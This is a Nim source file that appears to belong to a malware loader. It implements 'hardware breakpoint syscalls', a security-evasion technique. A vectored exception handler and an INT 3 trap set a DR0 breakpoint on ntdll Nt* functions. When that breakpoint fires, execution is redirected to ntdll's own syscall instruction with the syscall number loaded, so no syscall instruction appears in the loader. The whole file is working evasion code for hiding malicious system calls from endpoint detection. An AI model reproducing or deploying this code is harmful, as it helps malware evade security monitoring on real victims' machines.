#═══════════════════════════════════════════════════════════════
# HARDWARE BREAKPOINT SYSCALLS
# No syscall instruction in loader code.
# Uses DR0 + VEH to redirect execution to legitimate ntdll syscall;ret.
#
# Flow:
#   1. Register VEH handler at init
#   2. Find syscall;ret gadget in ntdll (reuse findSyscallAddr)
#   3. For each syscall:
#      a. Store SSN + target func address in globals
#      b. Trigger INT 3 → VEH Stage 1 sets DR0 = funcAddr
#      c. Call funcAddr → CPU hits DR0 → VEH Stage 2:
#         - Sets RAX = SSN, R10 = RCX, RIP = syscall;ret
#         - Clears DR0/DR7
#      d. Execution resumes at legitimate ntdll syscall;ret
#═══════════════════════════════════════════════════════════════

when defined(LOADER):
  when USE_HWBP_SYSCALLS:

    # EXCEPTION_POINTERS structure for VEH
    type
      HWBP_EXCEPTION_RECORD {.pure.} = object
        ExceptionCode: DWORD
        ExceptionFlags: DWORD
        ExceptionRecord: ptr HWBP_EXCEPTION_RECORD
        ExceptionAddress: PVOID
        NumberParameters: DWORD
        ExceptionInformation: array[15, ULONG_PTR]

      HWBP_M128A {.pure.} = object
        Low: uint64
        High: int64

      HWBP_CONTEXT {.pure.} = object
        P1Home: uint64
        P2Home: uint64
        P3Home: uint64
        P4Home: uint64
        P5Home: uint64
        P6Home: uint64
        ContextFlags: DWORD
        MxCsr: DWORD
        SegCs: WORD
        SegDs: WORD
        SegEs: WORD
        SegFs: WORD
        SegGs: WORD
        SegSs: WORD
        EFlags: DWORD
        Dr0: uint64
        Dr1: uint64
        Dr2: uint64
        Dr3: uint64
        Dr6: uint64
        Dr7: uint64
        Rax: uint64
        Rcx: uint64
        Rdx: uint64
        Rbx: uint64
        Rsp: uint64
        Rbp: uint64
        Rsi: uint64
        Rdi: uint64
        R8: uint64
        R9: uint64
        R10: uint64
        R11: uint64
        R12: uint64
        R13: uint64
        R14: uint64
        R15: uint64
        Rip: uint64
        FltSave: array[512, byte]
        VectorRegister: array[26, HWBP_M128A]
        VectorControl: uint64
        DebugControl: uint64
        LastBranchToRip: uint64
        LastBranchFromRip: uint64
        LastExceptionToRip: uint64
        LastExceptionFromRip: uint64

      HWBP_EXCEPTION_POINTERS {.pure.} = object
        ExceptionRecord: ptr HWBP_EXCEPTION_RECORD
        ContextRecord: ptr HWBP_CONTEXT

    type PVECTORED_EXCEPTION_HANDLER = proc(exceptionInfo: ptr HWBP_EXCEPTION_POINTERS): LONG {.stdcall.}

    proc AddVectoredExceptionHandler(First: ULONG, Handler: PVECTORED_EXCEPTION_HANDLER): pointer {.stdcall, dynlib: "kernel32", importc.}
    proc RemoveVectoredExceptionHandler(Handle: pointer): ULONG {.stdcall, dynlib: "kernel32", importc.}

    # Global state for VEH handler communication
    var
      hwbpSyscallAddr: pointer = nil     # Address of syscall;ret in ntdll (found once at init)
      hwbpTargetSSN: DWORD = 0           # SSN to place in RAX
      hwbpTargetFunc: uint64 = 0         # Nt* function address for DR0 breakpoint
      hwbpActive: bool = false           # Flag: are we in a HWBP syscall?
      hwbpVehHandle: pointer = nil       # Handle from AddVectoredExceptionHandler

    proc hwbpVehHandler(exceptionInfo: ptr HWBP_EXCEPTION_POINTERS): LONG {.stdcall.} =
      ## Two-stage VEH handler:
      ## Stage 1: EXCEPTION_BREAKPOINT (from INT 3) → set DR0 breakpoint
      ## Stage 2: EXCEPTION_SINGLE_STEP (from DR0 hit) → redirect to syscall;ret

      if not hwbpActive:
        return 0  # EXCEPTION_CONTINUE_SEARCH

      let code = exceptionInfo.ExceptionRecord.ExceptionCode
      let ctx = exceptionInfo.ContextRecord

      # Stage 1: INT 3 → set hardware breakpoint
      if cast[uint32](code) == 0x80000003'u32:  # STATUS_BREAKPOINT
        ctx.Dr0 = hwbpTargetFunc
        ctx.Dr7 = (ctx.Dr7 and not 0x0F'u64) or 0x01'u64  # Enable DR0 local exact
        ctx.Rip = ctx.Rip + 1  # Skip past INT 3 (1 byte)
        return -1  # EXCEPTION_CONTINUE_EXECUTION

      # Stage 2: DR0 breakpoint hit on Nt* function → redirect to syscall;ret
      if cast[uint32](code) == 0x80000004'u32:  # STATUS_SINGLE_STEP
        if ctx.Rip == ctx.Dr0:
          ctx.R10 = ctx.Rcx                        # syscall convention: R10 = first arg
          ctx.Rax = uint64(hwbpTargetSSN)           # SSN in RAX
          ctx.Rip = cast[uint64](hwbpSyscallAddr)   # → syscall;ret in ntdll
          ctx.Dr0 = 0                               # Clear breakpoint
          ctx.Dr7 = ctx.Dr7 and not 0x01'u64
          hwbpActive = false
          return -1  # EXCEPTION_CONTINUE_EXECUTION

      return 0  # Not ours — EXCEPTION_CONTINUE_SEARCH

    proc hwbpFindSyscallRet(baseAddr: int): pointer =
      ## Search forward from baseAddr for SYSCALL;RET (0F 05 C3) in ntdll
      for i in 0 ..< 30:
        let b1 = cast[ptr byte](baseAddr + i)[]
        let b2 = cast[ptr byte](baseAddr + i + 1)[]
        if b1 == 0x0F and b2 == 0x05:
          return cast[pointer](baseAddr + i)
      return nil

    proc initHwbpSyscalls(): bool =
      ## Initialize HWBP syscall system:
      ## 1. Register VEH handler (first handler)
      ## 2. Find syscall;ret address in ntdll

      hwbpVehHandle = AddVectoredExceptionHandler(1, hwbpVehHandler)
      if hwbpVehHandle == nil:
        when defined(VERBOSE): echo "[!] Failed to register HWBP VEH handler"
        return false

      # Find a clean syscall;ret in ntdll using any exported Nt function
      let ntdll = GetModuleHandleA("ntdll.dll")
      if ntdll == 0:
        when defined(VERBOSE): echo "[!] Failed to get ntdll handle"
        return false

      let anyFunc = cast[int](GetProcAddress(ntdll, "NtClose"))
      if anyFunc == 0:
        when defined(VERBOSE): echo "[!] Failed to resolve NtClose"
        return false

      hwbpSyscallAddr = hwbpFindSyscallRet(anyFunc)
      if hwbpSyscallAddr == nil:
        when defined(VERBOSE): echo "[!] Failed to find syscall;ret in ntdll"
        return false

      when defined(VERBOSE):
        echo &"[+] HWBP syscalls initialized: VEH registered, syscall;ret at {cast[int](hwbpSyscallAddr):#x}"
      return true

    # Typed function pointers for calling Nt* functions with correct arity
    # The compiler sets up RCX/RDX/R8/R9 and stack args per x64 calling convention
    # When call funcAddr executes, DR0 fires BEFORE any code runs at funcAddr
    # VEH redirects to syscall;ret with correct SSN and args still in registers

    type
      HwbpFunc1 = proc(a1: pointer): NTSTATUS {.stdcall.}
      HwbpFunc2 = proc(a1, a2: pointer): NTSTATUS {.stdcall.}
      HwbpFunc4 = proc(a1, a2, a3, a4: pointer): NTSTATUS {.stdcall.}
      HwbpFunc5 = proc(a1, a2, a3, a4, a5: pointer): NTSTATUS {.stdcall.}
      HwbpFunc6 = proc(a1, a2, a3, a4, a5, a6: pointer): NTSTATUS {.stdcall.}
      HwbpFunc7 = proc(a1, a2, a3, a4, a5, a6, a7: pointer): NTSTATUS {.stdcall.}
      HwbpFunc8 = proc(a1, a2, a3, a4, a5, a6, a7, a8: pointer): NTSTATUS {.stdcall.}
      HwbpFunc10 = proc(a1, a2, a3, a4, a5, a6, a7, a8, a9, a10: pointer): NTSTATUS {.stdcall.}
      HwbpFunc11 = proc(a1, a2, a3, a4, a5, a6, a7, a8, a9, a10, a11: pointer): NTSTATUS {.stdcall.}

    proc hwbpCall1(ssn: DWORD, funcAddr: pointer, a1: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc1](funcAddr)(a1)

    proc hwbpCall2(ssn: DWORD, funcAddr: pointer, a1, a2: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc2](funcAddr)(a1, a2)

    proc hwbpCall4(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc4](funcAddr)(a1, a2, a3, a4)

    proc hwbpCall5(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc5](funcAddr)(a1, a2, a3, a4, a5)

    proc hwbpCall6(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc6](funcAddr)(a1, a2, a3, a4, a5, a6)

    proc hwbpCall7(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6, a7: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc7](funcAddr)(a1, a2, a3, a4, a5, a6, a7)

    proc hwbpCall8(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6, a7, a8: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc8](funcAddr)(a1, a2, a3, a4, a5, a6, a7, a8)

    proc hwbpCall10(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6, a7, a8, a9, a10: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc10](funcAddr)(a1, a2, a3, a4, a5, a6, a7, a8, a9, a10)

    proc hwbpCall11(ssn: DWORD, funcAddr: pointer, a1, a2, a3, a4, a5, a6, a7, a8, a9, a10, a11: pointer): NTSTATUS =
      hwbpTargetSSN = ssn
      hwbpTargetFunc = cast[uint64](funcAddr)
      hwbpActive = true
      {.noRewrite.}: {.emit: """__asm__ __volatile__("int3");""".}
      return cast[HwbpFunc11](funcAddr)(a1, a2, a3, a4, a5, a6, a7, a8, a9, a10, a11)

    # Helper to resolve Nt* function address from ntdll
    proc hwbpGetFuncAddr(name: string): pointer =
      return cast[pointer](GetProcAddress(GetModuleHandleA("ntdll.dll"), name))

